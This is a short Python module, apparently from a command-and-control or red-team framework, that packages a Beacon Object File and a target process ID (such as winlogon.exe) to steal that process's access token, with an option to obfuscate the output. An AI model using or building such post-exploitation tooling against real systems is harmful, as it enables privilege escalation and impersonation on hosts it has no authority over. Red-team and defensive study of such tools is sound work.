import base64

from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult
from simaptic.server.utils.bof_packer import Packer


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:

        arch = context.params.get("Architecture", "x64")
        pid = int(context.params.get("Pid", "0") or "0")

        bof_file = context.module.bof.x64 if arch == "x64" else context.module.bof.x86
        bof_data = context.read_source_bytes(bof_file)
        b64_bof_data = base64.b64encode(bof_data).decode("utf-8")

        # Pack arguments: i = PID of process to steal token from
        packer = Packer()
        packer.addint(pid)  # i - target PID (e.g., winlogon.exe)

        output = context.main_menu.modulesv2.format_bof_output(
            bof_data_b64=b64_bof_data,
            hex_data=packer.getbuffer_data(),
            beacon_language=context.beacon_language,
            obfuscate=context.obfuscate,
        )
        if isinstance(output, ModuleResult):
            return output
        return ModuleResult(data=output)
